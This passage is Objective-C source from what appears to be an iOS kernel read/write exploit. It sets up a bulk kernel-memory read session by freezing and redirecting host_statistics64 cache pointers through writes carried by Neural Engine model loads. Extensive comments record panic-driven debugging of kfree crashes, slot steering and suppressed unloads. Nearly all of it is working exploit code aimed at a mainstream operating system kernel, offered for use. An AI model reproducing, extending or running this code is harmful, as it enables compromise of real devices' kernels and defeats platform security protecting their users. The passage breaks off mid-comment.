#import "krw_internal.h"
#import "cy_vm_stats.h"

#import <mach/mach.h>
#import <mach/mach_host.h>
#import <mach/mach_time.h>
#import <string.h>
#import <unistd.h>

static NSString *const KRWBulkErrorDomain = @"com.0xjohnny.krw";
static const uint64_t kBulkPageSize = 0x4000ULL;
static const NSUInteger kBulkPrimeCalls = 16;
static const NSUInteger kBulkWindowLimit = 262144;
static const NSUInteger kBulkPollLimit = 524288;
// A two-map max carrier can complete its final mapped store after the first
// clean observation of the cache data field. Require consecutive matching
// reads before declaring a retarget settled, and re-verify through the ack
// cache immediately before every copyout dereferences the field.
static const NSUInteger kBulkPointerStabilityReads = 3;
static const useconds_t kBulkPointerStabilityDelayUS = 20 * 1000;
static const NSUInteger kBulkPointerVerifyRounds = 3;
static const NSTimeInterval kBulkPointerSettleBudgetSeconds = 1.0;
// Panic #4/#5/#6 all land 34-38 s after the freeze with an identical
// signature: a deterministic timer, not a race. The carrier's held final
// mapped store flushes when the ANE idles out (~38 s) and smears a 16-byte
// carrier structure over the entry. The settle loop's ack reads are pure
// kernel calls (no ANE activity), so the ANE idles inside the window and the
// mismatch line catches the flush; repair then restores the entry.
static const NSTimeInterval kFreezeSettleBudgetSeconds = 42.0;
static const NSTimeInterval kRetargetSettleBudgetSeconds = 0.5;
// The ANE carrier idles out roughly 38 s after its last load and flushes a
// held final mapped store -- a 16-byte carrier structure that smears the bulk
// cache entry (panics #4-#7, all +34..39 s after the last carrier activity).
// A keep-alive ping every 15 s on the exact path (synchronous store,
// transport-locked) keeps the carrier awake so the flush never fires.
// 5 s, not 15: aned's idle teardown fires ~30 s after the last XPC message;
// a 5 s ping leaves 6x margin, and the ping is a fire-and-forget send that
// resets the timer even when the reply starves (panic #13).
static const NSTimeInterval kKeepAlivePingIntervalSeconds = 5.0;
// The late carrier store can land any time between reads; the frozen entry
// makes every third-party host_statistics64(3,>=4) copy from entry+0x18, so
// damage must be caught within one poll cycle. A dispatch source on a global
// user-initiated queue (sources spawn nothing -- unlike the utility-queue
// block panic #8 proved never gets scheduled under memory pressure).
static const NSTimeInterval kWatchdogIntervalSeconds = 1.0;
// beta47 instrument B (handle-hunt candidate 2 recon):
// docs/plan-handle-hunt.md. The family-B bomb's kfree address is a static
// __DATA pointer (KC base + 0x4883558; smear family 0xb887368-0xb887958).
// beta48: the window is narrowed to the smear family itself
// (0xb887300-0xb887a00, 112 windows) -- panic #16 showed the bomb
// detonates at far=x8=0xfffffe000b887368 inside it. beta49 (run of
// 2026-12-31 16:40, chain-20261231-164050.log) captured the full S1
// snapshot: the region is NOT all-zero at rest -- 42 non-zero qwords,
// including three slot pointers at +0x1e0/e8/f0 aimed at base+0x258
// (= link 0xb887558, panic #11's kfree address) and a stride-0x10
// pointer run at +0x668..+0x698. The bomb's far (offset 0x68) is zero
// at rest. S2 died 12 windows in (bomb at carrier-ready +~130 s under
// the storm), so beta50 retires the S1 read: the baseline is embedded
// below and S2 diffs against it -- one 112-window storm instead of
// two, finishing well before the bomb. Slide-relative entries store
// the base-relative offset (kernel pointers in the window and its
// neighbours slide with the kernelcache); the rest are literals. Two
// S1 entries were hidden by the 40-cap and are treated as zero.
static const uint64_t kSmearWindowLinkStart = 0xfffffe000b887300ULL;
static const uint64_t kSmearWindowLinkEnd = 0xfffffe000b887a00ULL;
static const NSUInteger kSmearLogCap = 80;

typedef struct {
    uint16_t offset;
    int64_t value;      // base-relative when slideRelative, else literal
    uint8_t slideRelative;
} KRWSmearBaselineEntry;

// beta53 -- the probe set. The bomb's fuse is anchored at the FIRST SMEAR
// window retarget load +~72-75 s (beta49 S1-start+85, beta51 S2-start+71,
// beta52 S2-start+75 with REPAIR in flight), and the full 112-window read
// (66 s) eats nearly the whole fuse -- every full-window run died at the
// fuse. So probe only the 16-byte windows that hold data: the baseline
// offsets (16-byte-aligned, deduped) plus the bomb's far 0xb887368 (window
// offset 0x60) and panic #11's kfree node 0xb887558 (offset 0x250). 30
// windows ~ 17 s per snapshot: S2 + REPAIR + S2B fit inside the fuse, and
// if the bomb's teardown walks the window, a repaired window may not
// detonate at all -- that is the experiment.
// beta54: trimmed to the 12 critical windows. Beta53's 30-probe snapshot
// took 56 s (1.87 s/probe -- retarget + confirm + gap-restore per probe),
// so S2(56) + REPAIR(9) died at the fuse again (S2-start +65 s). 12 probes
// ~ 22 s per snapshot: S2(22) + REPAIR(9) + S2B(22) = ~53 s, ~20 s inside
// the fuse. The set keeps every verdict-bearing offset: the bomb's far
// 0x60, the bind range 0xd0/0xe0, the per-run repinned pointers 0x160/0x240
// /0x4a0/0x650, the slots 0x1e0, the counter 0x220, panic #11's kfree node
// 0x250, and 0x3d0/0x660 (list head + counter neighbours).
static const uint16_t kSmearProbeWindows[] = {
    0x060, 0x0d0, 0x0e0, 0x160, 0x1e0, 0x220,
    0x240, 0x250, 0x3d0, 0x4a0, 0x650, 0x660,
};

// beta58 -- slot-steer the kfree bomb. Panics 172904 (beta54), 173812
// (beta55), 174715 (beta56) and 180724 (beta57) are ALL the same panic:
// "kfree: addr slide+0xb887558 not found in any zone" (slides verified:
// 0x40B88000 / 0x525DB000 / 0x40B44000 / 0x44E40000). The victim is the
// SMEAR window's SLOT TARGET: the slots at +0x1e0/e8/f0 aim at base+0x258
// at rest, and some teardown kfree's base+0x258. Beta57 repaired the slots
// back to the baseline -- i.e. back to the bomb's own target -- and the
// bomb detonated on the repaired window (probe 5/12, freeze+~49, panic
// #18; #16/#17's aperture faults at slide+0xb887958 are the same event's
// earlier face). So writing the baseline back cannot disarm the bomb; the
// question is where teardown gets the victim address: does it kfree the
// slot's CURRENT target (steerable at repair time), or a load-time copy of
// it stashed in the program resource (needs the kext table walk)? Diagnostic:
// repair the three slot qwords to base+0x1000 instead of base+0x258. The
// next panic's victim address is the answer -- slide+0xb888300 = live slot
// (then steer to a valid kalloc'd chunk next), slide+0xb887558 = program-
// side copy (kext walk). No other behavior changes.
static const uint16_t kSmearSlotSteerQwords[] = {0x1e0, 0x1e8, 0x1f0};
// beta61: the steer target moves from base+0x1000 to base+0x060. Beta59/60
// both HUNG on the first steer write (reply starved 30 s, panic 181756 /
// 182533, victim still x8=slide+0xb887558): base+0x1000 is OUTSIDE the
// SMEAR window (ends +0xa00) and x9=base+0x1000 appears in EVERY panic
// (58/59/60) including beta58's, where no steer was ever written -- it is
// the engine's own bind target. A steer to base+0x1000 makes the engine's
// bind chase an out-of-window pointer and starve the reply; beta57's
// same-value baseline write never did. base+0x060 is IN-window static:
// the steer lands without a bind overrun, and the panic victim still
// answers -- slide+0xb887360 = LIVE slot (steerable -> aim it at a valid
// kalloc'd chunk next); slide+0xb887558 = load-time program-side copy
// (kext table walk).
static const int64_t kSmearSlotSteerOffset = 0x060;  // base-relative

// beta60 -- warm-then-steer, with hang-naming emits. The bomb (panics
// 180724/181403/181756: kfree or aperture, victim x8=slide+0xb887558,
// pc-link 0x8d22b24, task aned) fires at PROBE-PHASE-START +~30-50 s in
// every run -- the carrier-prep orphans' idle teardown, no window position
// outruns it. Beta59's first probe-phase write was the 0x1e0 steer and it
// HUNG 30 s (no SLOT-STEER line, then the panic); beta57's baseline-valued
// write to the same qword succeeded. Hypothesis: writing a NEW value into
// a live slot starves the engine's reply; writing the same value back is a
// no-op. Beta60: two known-good baseline writes at 0x060 first (proves the
// write path), then the steer, every write bracketed by pre/post emits so a
// hang names itself. Verdict tree:
//  - steer lines ok, next panic victim slide+0xb888300 -> LIVE slot,
//    steer it to a kfree-safe chunk next;
//  - steer lines ok, victim slide+0xb887558 -> load-time copy in the
//    program resource -> kext table walk;
//  - hang on the first steer line -> live-slot writes starve the reply;
//    steer must go somewhere else (slot target, or after the bomb).
static const uint16_t kSmearWarmQwords[] = {0x060, 0x068};

static const KRWSmearBaselineEntry kSmearBaseline[] = {
    {0x0d8, 0x0f8, 1},          {0x0e0, 0x0f8, 1},
    {0x128, 0x20000, 0},        {0x140, 0x178, 1},
    {0x168, -0x13108, 1},       {0x180, 0x0a, 0},
    {0x1e0, 0x258, 1},          {0x1e8, 0x258, 1},
    {0x1f0, 0x258, 1},          {0x220, 0x3f800000, 0},
    {0x228, 0x3501, 0},         {0x240, 0x900000000, 0},
    {0x248, -0x13108, 1},       {0x3d0, 0x1d8, 1},
    {0x3e0, 0x7b0, 1},          {0x3e8, 0x7c8, 1},
    {0x430, 0x1, 0},            {0x448, -1, 0},
    {0x490, -0x60, 1},          {0x498, -0x58, 1},
    {0x4a8, -0x131d0, 1},       {0x4b0, -0x131c8, 1},
    {0x4c0, 0x750, 1},          {0x4c8, 0x758, 1},
    {0x4f0, 0xd8, 1},           {0x4f8, 0xe8, 1},
    {0x5b0, 0x40000, 0},        {0x5c8, 0x0c, 0},
    {0x628, 0x668, 1},          {0x630, 0x6b0, 1},
    {0x638, 0x6b8, 1},          {0x658, -0x13108, 1},
    {0x660, 0x1, 0},            {0x668, -0x20a8, 1},
    {0x670, -0x2098, 1},        {0x678, -0x2088, 1},
    {0x680, -0x2078, 1},        {0x688, -0x2068, 1},
    {0x690, -0x2058, 1},        {0x698, -0x2048, 1},
};

// Baseline expected value for one qword (0 when no baseline entry matches).
static uint64_t KRWSmearExpectedQword(uint64_t base, uint64_t qwordOffset) {
    for (size_t entry = 0;
         entry < sizeof(kSmearBaseline) / sizeof(kSmearBaseline[0]);
         ++entry) {
        const KRWSmearBaselineEntry *baseline = &kSmearBaseline[entry];
        if (baseline->offset != qwordOffset) continue;
        return baseline->slideRelative
            ? (uint64_t)(base + baseline->value)
            : (uint64_t)baseline->value;
    }
    return 0;
}
// Progress heartbeat every 32 windows (~22 s): a stalled read must be
// distinguishable from a slow one in the chain log. Set only around the
// S1/S2 snapshots (main thread, before the watchdog starts).
static const NSUInteger kSmearProgressStride = 32;
static NSString *sKRWSmearProgressTag;
static const uint64_t kBulkSessionLimitMilliseconds =
    30ULL * 60ULL * 1000ULL;
#if !KRW_SETUP_ONLY
static const size_t kObservedWriteBufferLimit = 1U << 20;
#endif

_Static_assert(CYANIDE_HOST_VM_INFO64_COUNT == 0x68,
               "24B156 HOST_VM_INFO64 count changed");

static BOOL BulkUsesComposedExactWrite(const KRWTarget *target) {
    return target && target->transientZeroWrite;
}

static uint64_t BulkElapsedMilliseconds(uint64_t startTicks) {
    if (!startTicks) return 0;
    static mach_timebase_info_data_t timebase;
    static dispatch_once_t onceToken;
    dispatch_once(&onceToken, ^{
        mach_timebase_info(&timebase);
    });
    uint64_t elapsedTicks = mach_absolute_time() - startTicks;
    __uint128_t nanoseconds = (__uint128_t)elapsedTicks * timebase.numer /
        timebase.denom;
    return (uint64_t)(nanoseconds / 1000000ULL);
}

// Each poll reuses caller-provided storage and does not allocate. Repeated ANE
// model creation can damage the app heap while the trigger is active, so an
// NSData creation at this point can abort the process. The caller owns `out`,
// which holds exactly `expectedCount` 32-bit words for one kernel copyout.
static kern_return_t BulkHostStatisticsFill(
    host_flavor_t flavor, mach_msg_type_number_t expectedCount,
    NSUInteger calls, uint32_t *out,
    mach_msg_type_number_t *lastCount) {
    if (expectedCount == 0 || expectedCount > CYANIDE_HOST_VM_INFO64_COUNT) {
        return KERN_FAILURE;
    }
    if (calls == 0) calls = 1;
    kern_return_t result = KERN_FAILURE;
    mach_msg_type_number_t count = 0;
    for (NSUInteger index = 0; index < calls; ++index) {
        memset(out, 0, (size_t)expectedCount * sizeof(uint32_t));
        count = expectedCount;
        result = host_statistics64(mach_host_self(), flavor,
                                   (host_info64_t)out, &count);
        if (result != KERN_SUCCESS || count != expectedCount) break;
    }
    if (lastCount) *lastCount = count;
    return result;
}

static NSData *BulkHostStatisticsCacheCopy(
    host_flavor_t flavor, mach_msg_type_number_t expectedCount,
    NSUInteger calls, kern_return_t *lastReturn,
    mach_msg_type_number_t *lastCount) {
    if (expectedCount == 0 || expectedCount > CYANIDE_HOST_VM_INFO64_COUNT) return nil;
    uint32_t words[CYANIDE_HOST_VM_INFO64_COUNT] = {0};
    mach_msg_type_number_t count = 0;
    kern_return_t result = BulkHostStatisticsFill(
        flavor, expectedCount, calls, words, &count);
    if (lastReturn) *lastReturn = result;
    if (lastCount) *lastCount = count;
    if (result != KERN_SUCCESS || count != expectedCount) return nil;
    return [NSData dataWithBytes:words
                         length:(NSUInteger)expectedCount * sizeof(uint32_t)];
}

@interface KRWContext (BulkSessionPrivate)
- (BOOL)bulkReadAtAddress:(uint64_t)address
                   output:(void *)output
                     size:(size_t)size
                    error:(NSError **)error;
#if !KRW_SETUP_ONLY
- (BOOL)observedWriteBufferAtAddress:(uint64_t)address
                               input:(const void *)input
                                size:(size_t)size
                               error:(NSError **)error;
#endif
- (BOOL)setBulkReadDataPointer:(uint64_t)value
                    forceExact:(BOOL)forceExact
                         error:(NSError **)error;
- (BOOL)copyBulkReadAcknowledgedPointer:(uint64_t *)value
                                  error:(NSError **)error;
- (nullable NSData *)copyBulkReadAcknowledgedWindowWithError:(NSError **)error;
- (BOOL)settleBulkReadPointer:(uint64_t)expectedPointer
                        count:(uint32_t)expectedCount
                       budget:(NSTimeInterval)budgetSeconds
                          tag:(NSString *)tag
                        error:(NSError **)error;
- (BOOL)repairBulkReadPointer:(uint64_t)expectedPointer
                        count:(uint32_t)expectedCount
                        error:(NSError **)error;
- (BOOL)settleOrRepair:(uint64_t)expectedPointer
                 count:(uint32_t)expectedCount
                budget:(NSTimeInterval)budgetSeconds
                   tag:(NSString *)tag
                 error:(NSError **)error;
- (void)startKeepAlivePing;
- (void)stopKeepAlivePing;
- (void)startWatchdog;
- (void)stopWatchdog;
- (void)smearSnapshotAgainstBaselineWithTag:(NSString *)tag;
- (void)smearProbeAgainstBaselineWithTag:(NSString *)tag;
- (NSUInteger)smearRepairBaselineWithTag:(NSString *)tag;
- (BOOL)waitForBulkReadDataPointer:(uint64_t)value
                             error:(NSError **)error;
#if !KRW_SETUP_ONLY
- (BOOL)waitForBulkReadValue:(uint64_t)value
                   atAddress:(uint64_t)address
                       error:(NSError **)error;
#endif
- (void)releaseObservedLoadResult:(nullable KRWModelLoadResult *)result;
- (BOOL)performBulkReadSessionTeardownWithError:(NSError **)error;
@end

static BOOL KRWBulkRead(KRWContext *context, uint64_t address,
                        void *output, size_t size, NSError **error) {
    return [context bulkReadAtAddress:address output:output size:size
                                error:error];
}

static BOOL KRWSessionWrite(KRWContext *context, uint64_t address,
                            const void *input, size_t size, NSError **error) {
#if KRW_SETUP_ONLY
    return [context aneWriteAtAddress:address input:input size:size
                                error:error];
#else
    return [context observedWriteBufferAtAddress:address input:input size:size
                                           error:error];
#endif
}

@implementation KRWContext (BulkSession)

#pragma mark - Acknowledged bulk cache session

- (BOOL)isBulkReadSessionActive {
    return _bulk.active;
}

- (BOOL)beginBulkReadSessionWithError:(NSError **)error {
    if (_bulk.active) {
        return [self fail:@"a bulk kernel read session is already open"
                         code:84 error:error];
    }
    if (!self.ready) {
        return [self fail:@"bulk session requires initialized kernel I/O"
                         code:84 error:error];
    }

    uint64_t control = 0;
    uint64_t originalData = 0;
    uint64_t ackControl = 0;
    uint64_t ackOriginalData = 0;
    uint64_t primaryPointerField = 0;
    uint64_t imageEnd = 0;
    uint64_t originalEnd = 0;
    uint64_t ackOriginalEnd = 0;
    const size_t windowSize =
        (size_t)_target.bulkReadCount * sizeof(uint32_t);
    const size_t ackWindowSize =
        (size_t)_target.bulkReadAckCount * sizeof(uint32_t);
    if (_target.bulkReadControlBase == 0 ||
        _target.bulkReadDataBase == 0 ||
        _target.bulkReadFlavor == 0 ||
        _target.bulkReadCount == 0 ||
        _target.bulkReadAckControlBase == 0 ||
        _target.bulkReadAckDataBase == 0 ||
        _target.bulkReadAckFlavor == 0 ||
        _target.bulkReadAckCount == 0 ||
        _target.bulkReadCount > CYANIDE_HOST_VM_INFO64_COUNT ||
        _target.bulkReadAckCount > CYANIDE_HOST_VM_INFO64_COUNT ||
        windowSize != 16 || ackWindowSize < sizeof(uint64_t) ||
        ackWindowSize > kBulkPageSize ||
        __builtin_add_overflow(_target.bulkReadControlBase,
                               self.slide, &control) ||
        __builtin_add_overflow(_target.bulkReadDataBase,
                               self.slide, &originalData) ||
        __builtin_add_overflow(_target.bulkReadAckControlBase,
                               self.slide, &ackControl) ||
        __builtin_add_overflow(_target.bulkReadAckDataBase,
                               self.slide, &ackOriginalData) ||
        __builtin_add_overflow(control, 0x18ULL, &primaryPointerField) ||
        __builtin_add_overflow(self.runtimeKernelBase, _target.imageSize,
                               &imageEnd) ||
        __builtin_add_overflow(originalData, windowSize, &originalEnd) ||
        __builtin_add_overflow(ackOriginalData, ackWindowSize,
                               &ackOriginalEnd) ||
        control < self.runtimeKernelBase || control + 0x28 > imageEnd ||
        originalData < self.runtimeKernelBase || originalEnd > imageEnd ||
        ackControl < self.runtimeKernelBase || ackControl + 0x28 > imageEnd ||
        ackOriginalData < self.runtimeKernelBase || ackOriginalEnd > imageEnd ||
        ackControl == control || ackOriginalData == originalData ||
        primaryPointerField < self.runtimeKernelBase ||
        primaryPointerField + ackWindowSize > imageEnd) {
        return [self fail:@"bulk cache address invariant failed"
                         code:84 error:error];
    }

    // beta47 instrument A (candidate 1): arm the connection reply hook's
    // trace at the VERY TOP of begin -- beta47 armed it after the _primitives
    // switch, and beta47/48 runs 2-3 stalled in the prime/freeze region below
    // (bombs at carrier-ready +147/+173 s, zero diagnostic lines). Armed
    // here, every connection reply from the pre-prime restore on lands in the
    // fsync-durable chain log: a stalled run names the load that hangs, a
    // settled run yields the full handle sample (a nonzero handle on any
    // err=53 reply is the answer).
    __weak typeof(self) replyTraceSelf = self;
    [_transport setReplyTraceBlock:^(NSString *line) {
        [replyTraceSelf emit:line];
    }];
    [self emit:[NSString stringWithFormat:@"KRW REPLY HOOK %@",
        [_transport replyHookStatus]]];

    // beta55: suppressUnloads from the VERY TOP of begin. The bomb is the
    // driver's teardown of a program whose driver-side resource field the
    // carrier's redirect engine smeared; teardown runs on the next UNLOAD.
    // Beta52/53/54 all died exactly REPAIR-start +9 s (42 writes x ~0.2 s:
    // the write-back completes, then the delayed 1.5 s unload tickets for
    // the S2+REPAIR loads all drain and the teardown walk detonates) -- and
    // no crash report, no panic-full: the app itself dies. Beta51's
    // suppress-on-first-repair flipped it only after dozens of unloads had
    // already run (died 3 s later in inspect). Zero tickets for the whole
    // session strictly dominates: leak the programs (carrier prep already
    // holds 159; the hold is 4.6 GB), never unload, never tear down, never
    // detonate. The per-load tickets still decrement the pending counter
    // (performUnloadTicket's suppress path leaks the objects and keeps the
    // counter honest).
    _transport.suppressUnloads = YES;

    // A previous Cyanide process killed mid-session can leave the two
    // host_statistics64 output pointers aimed at its last read target. The
    // next prime would write statistics into that stale address (observed as
    // an SPTM write fault on M1). Put both back on this target's data buffers
    // before the first prime; the marker can then be safely recovered without
    // a reboot.
    NSError *prePrimeRestoreError = nil;
    if (![self composedWrite64AtAddress:control + 0x18
                                  value:originalData
                                  error:&prePrimeRestoreError] ||
        ![self composedWrite64AtAddress:ackControl + 0x18
                                  value:ackOriginalData
                                  error:&prePrimeRestoreError]) {
        return [self fail:[NSString stringWithFormat:
            @"bulk pre-prime output pointer restore failed: %@",
            prePrimeRestoreError.localizedDescription ?: @"unknown"]
                     code:84 error:error];
    }

    kern_return_t hostReturn = KERN_FAILURE;
    mach_msg_type_number_t hostCount = 0;
    NSData *prime = BulkHostStatisticsCacheCopy(
        _target.bulkReadFlavor, _target.bulkReadCount,
        kBulkPrimeCalls, &hostReturn, &hostCount);
    if (!prime || prime.length != windowSize) {
        return [self fail:[NSString stringWithFormat:
            @"bulk primary-cache prime failed kr=0x%x count=%u",
            hostReturn, hostCount] code:84 error:error];
    }
    NSData *ackPrime = BulkHostStatisticsCacheCopy(
        _target.bulkReadAckFlavor, _target.bulkReadAckCount,
        kBulkPrimeCalls, &hostReturn, &hostCount);
    if (!ackPrime || ackPrime.length != ackWindowSize) {
        return [self fail:[NSString stringWithFormat:
            @"bulk acknowledgement-cache prime failed kr=0x%x count=%u",
            hostReturn, hostCount] code:84 error:error];
    }

    // Publish cleanup state before either record is frozen. A carrier error
    // can still leave its mapped store visible, so teardown must be able to
    // restore a partially configured session.
    memset(&_bulk, 0, sizeof(_bulk));
    _bulk.active = YES;
    _bulk.control = control;
    _bulk.originalData = originalData;
    _bulk.currentData = originalData;
    _bulk.pointerUncertain = NO;
    _bulk.ackControl = ackControl;
    _bulk.ackOriginalData = ackOriginalData;
    _bulk.ackCurrentData = ackOriginalData;
    _bulk.ackPointerUncertain = NO;
    _bulk.ackReady = NO;
    _bulk.windowCount = 0;
    _bulk.pointerPollCount = 0;
    _bulk.valuePollCount = 0;
    _bulk.startTicks = mach_absolute_time();

    NSError *ackError = nil;
    BOOL freezeAckLast = [self write64MaxAtAddress:ackControl
                                             value:UINT64_MAX
                                             error:&ackError];
    BOOL freezeAckCurrent = freezeAckLast &&
        [self write64MaxAtAddress:ackControl + 8 value:0x100
                            error:&ackError];
    NSData *ackFrozen = freezeAckCurrent ? BulkHostStatisticsCacheCopy(
        _target.bulkReadAckFlavor, _target.bulkReadAckCount, 1,
        &hostReturn, &hostCount) : nil;
    if (!ackFrozen || ackFrozen.length != ackWindowSize) {
        NSError *cleanupError = nil;
        BOOL cleaned = [self endBulkReadSessionWithError:&cleanupError];
        return [self fail:[NSString stringWithFormat:
            @"bulk acknowledgement-cache freeze failed: %@; "
             "kr=0x%x count=%u cleanup=%@%@",
            ackError.localizedDescription ?: @"unknown", hostReturn,
            hostCount, cleaned ? @"succeeded" : @"failed",
            cleanupError ? [NSString stringWithFormat:@" (%@)",
                cleanupError.localizedDescription] : @""]
                         code:84 error:error];
    }

    _bulk.ackPointerUncertain = YES;
    KRWModelLoadResult *ackZeroResult = nil;
    KRWModelLoadResult *ackMaxResult = nil;
    BOOL redirected = NO;
    if (BulkUsesComposedExactWrite(&_target) && _target.zeroMapCount == 1) {
        // H12's carrier returns only after both stores are visible, so its
        // successful zero load can be released as soon as the cache confirms
        // the final pointer.
        redirected = [self composedWrite64AtAddress:ackControl + 0x18
                                               value:primaryPointerField
                                      zeroLoadResult:&ackZeroResult
                                       maxLoadResult:&ackMaxResult
                                               error:&ackError];
    } else {
        // H18 must retain its bounded settle here: this cache cannot safely
        // observe its own temporarily zero pointer. iPad uses direct exact.
        redirected = [self write64ExactAtAddress:ackControl + 0x18
                                      value:primaryPointerField
                                      error:&ackError];
    }
    uint64_t observedPointer = 0;
    if (redirected) {
        _bulk.ackCurrentData = primaryPointerField;
        _bulk.ackPointerUncertain = NO;
        redirected = [self copyBulkReadAcknowledgedPointer:&observedPointer
                                                     error:&ackError];
        if (redirected && observedPointer != originalData) {
            // A previously interrupted session (or a different kernel state)
            // can leave the primary cache pointed somewhere other than the
            // target's data base.  Adopt the observed pointer as this
            // session's baseline: every read retargets it before a copyout
            // and teardown restores this observed value, so nothing depends
            // on the target value matching the live kernel state.
            uint64_t observedEnd = 0;
            BOOL adoptable =
                KRWIsCanonicalKernelAddress(observedPointer) &&
                !__builtin_add_overflow(observedPointer,
                                        (uint64_t)windowSize - 1,
                                        &observedEnd) &&
                KRWIsCanonicalKernelAddress(observedEnd);
            if (adoptable) {
                originalData = observedPointer;
                _bulk.originalData = originalData;
                _bulk.currentData = originalData;
            } else {
                redirected = NO;
                ackError = [NSError errorWithDomain:KRWBulkErrorDomain code:84
                    userInfo:@{NSLocalizedDescriptionKey:
                        [NSString stringWithFormat:
                            @"acknowledgement cache observed %@ instead of %@",
                            KRWHex64(observedPointer), KRWHex64(originalData)]}];
            }
        }
        if (!redirected && !ackError) {
            ackError = [NSError errorWithDomain:KRWBulkErrorDomain code:84
                userInfo:@{NSLocalizedDescriptionKey:
                    [NSString stringWithFormat:
                        @"acknowledgement cache observed %@ instead of %@",
                        KRWHex64(observedPointer), KRWHex64(originalData)]}];
        }
    }
    if (!redirected) {
        NSError *cleanupError = nil;
        BOOL cleaned = [self endBulkReadSessionWithError:&cleanupError];
        return [self fail:[NSString stringWithFormat:
            @"bulk acknowledgement-cache redirect failed: %@; cleanup=%@%@",
            ackError.localizedDescription ?: @"unknown",
            cleaned ? @"succeeded" : @"failed",
            cleanupError ? [NSString stringWithFormat:@" (%@)",
                cleanupError.localizedDescription] : @""]
                         code:84 error:error];
    }
    [self releaseObservedLoadResult:ackZeroResult];
    [self releaseObservedLoadResult:ackMaxResult];
    _bulk.ackReady = YES;

    NSError *freezeError = nil;
    BOOL freezeLast = [self write64MaxAtAddress:control
                                          value:UINT64_MAX
                                          error:&freezeError];
    BOOL freezeCurrent = freezeLast &&
        [self write64MaxAtAddress:control + 8 value:0x100
                            error:&freezeError];
    if (!freezeCurrent) {
        NSError *cleanupError = nil;
        BOOL cleaned = [self endBulkReadSessionWithError:&cleanupError];
        return [self fail:[NSString stringWithFormat:
            @"bulk primary-cache freeze failed: %@; cleanup=%@%@",
            freezeError.localizedDescription ?: @"unknown",
            cleaned ? @"succeeded" : @"failed",
            cleanupError ? [NSString stringWithFormat:@" (%@)",
                cleanupError.localizedDescription] : @""]
                         code:84 error:error];
    }
    // beta57 -- probe+repair INSIDE the freeze settle, before the bomb.
    // The fuse is anchored at the freeze write (beta54: +73.8, beta55:
    // +73.8 exact; beta56: +63 mid-repair -- "carrier-ready +77" of
    // beta42-46 was this same anchor, freeze-write ~= carrier-ready +~2 s).
    // Beta56's interleaved probe ran AFTER the 42 s settle, so its write-
    // back ended at freeze+~80 and the bomb arrived at +74 mid-probe
    // (window 6/12). The repair has to complete inside ~+70: run it HERE,
    // immediately after the freeze write -- 12 windows x ~2-3.5 s = ~30-42 s,
    // done by freeze+~45, well inside the fuse. Then the FREEZE settle runs
    // to completion AFTER the probe (the probe's retargets move entry+0x18;
    // the gap-restore puts it back; the settle's ack reads must run after
    // the probe anyway), which also covers the probe racing the delayed
    // two-map store. Cross-check: the NEXT run's S2 diff shows whether the
    // write-back held. If the bomb still fires on a repaired window, the
    // follow-up is the watchdog re-repairing the 12 windows for the
    // session's life.
    {
        double fuseTicks = (double)BulkElapsedMilliseconds(_bulk.startTicks);
        [self emit:[NSString stringWithFormat:@"KBULK FUSE probe start "
                          @"t=%+.1fs", fuseTicks / 1000.0]];
    }
    // beta62 route A: the read-only recon pointer chase runs FIRST (it
    // anchors no fuse -- no writes), then the S2 probe+repair as before.
    // The chase's verdict lines (hop dumps, TABLE-SHAPED hits, DISP
    // tables) land in the fsync-durable log even if the bomb fires
    // mid-chase or mid-settle.
    [self smearReconChaseHeapPointersWithTag:@"R1"];
    [self smearProbeAgainstBaselineWithTag:@"S2"];
    {
        double fuseTicks = (double)BulkElapsedMilliseconds(_bulk.startTicks);
        [self emit:[NSString stringWithFormat:@"KBULK FUSE probe done "
                          @"t=%+.1fs", fuseTicks / 1000.0]];
    }

    // The H18 max carrier can touch the neighboring qwords. The 24B156 panic
    // pins the disease precisely: the subtype-5 two-map carrier's final mapped
    // store can land after the load returns and overwrite entry+0x18/+0x20
    // with a 16-byte carrier structure -- a signed zone pointer plus a small
    // integer (far was a signed zone pointer, not the signed original; the
    // copyout count read back 2 instead of 4). A single read-back observes the
    // clean first store before the late store lands. Panics #4-#6 place the
    // late store at a deterministic ~38 s after the freeze (the ANE idling out
    // and flushing its held final store), so settle across a 42 s budget --
    // the ack reads keep no ANE activity alive, the flush lands inside the
    // window, and the mismatch line times it; repair restores data and count.
    NSError *afterFreezeError = nil;
    if (![self settleOrRepair:originalData
                        count:(uint32_t)_target.bulkReadCount
                       budget:kFreezeSettleBudgetSeconds
                          tag:@"FREEZE"
                        error:&afterFreezeError]) {
        NSError *cleanupError = nil;
        BOOL cleaned = [self endBulkReadSessionWithError:&cleanupError];
        return [self fail:[NSString stringWithFormat:
            @"bulk primary-cache pointer settle failed: %@; cleanup=%@%@",
            afterFreezeError.localizedDescription ?: @"unknown",
            cleaned ? @"succeeded" : @"failed",
            cleanupError ? [NSString stringWithFormat:@" (%@)",
                cleanupError.localizedDescription] : @""]
                         code:84 error:error];
    }
    [self emit:[NSString stringWithFormat:
        @"KBULK FREEZE_POINTER settled=%@ count=%lu",
        KRWHex64(originalData), (unsigned long)_target.bulkReadCount]];
    NSData *frozen = BulkHostStatisticsCacheCopy(
        _target.bulkReadFlavor, _target.bulkReadCount, 1,
        &hostReturn, &hostCount);
    if (!frozen || frozen.length != windowSize) {
        NSError *cleanupError = nil;
        BOOL cleaned = [self endBulkReadSessionWithError:&cleanupError];
        return [self fail:[NSString stringWithFormat:
            @"bulk frozen-cache check failed kr=0x%x count=%u; cleanup=%@%@",
            hostReturn, hostCount, cleaned ? @"succeeded" : @"failed",
            cleanupError ? [NSString stringWithFormat:@" (%@)",
                cleanupError.localizedDescription] : @""]
                         code:84 error:error];
    }

    // Brackets the first copyout: a late store landing during or right after
    // the frozen check would otherwise persist into the live session.
    NSError *frozenSettleError = nil;
    if (![self settleOrRepair:originalData
                        count:(uint32_t)_target.bulkReadCount
                       budget:kBulkPointerSettleBudgetSeconds
                          tag:@"FROZEN"
                        error:&frozenSettleError]) {
        NSError *cleanupError = nil;
        BOOL cleaned = [self endBulkReadSessionWithError:&cleanupError];
        return [self fail:[NSString stringWithFormat:
            @"bulk frozen-cache pointer settle failed: %@; cleanup=%@%@",
            frozenSettleError.localizedDescription ?: @"unknown",
            cleaned ? @"succeeded" : @"failed",
            cleanupError ? [NSString stringWithFormat:@" (%@)",
                cleanupError.localizedDescription] : @""]
                         code:84 error:error];
    }

    // Socket setup and the demo share this temporary ANE read implementation.
    // Switch the complete function pair once. Session teardown restores the
    // carrier that initialization selected, including an active socket.
    _primitives = (KRWPrimitivePair){
        .read = KRWBulkRead,
        .write = KRWSessionWrite,
    };

    // beta51 instrument B: the smear-window snapshot runs HERE -- right
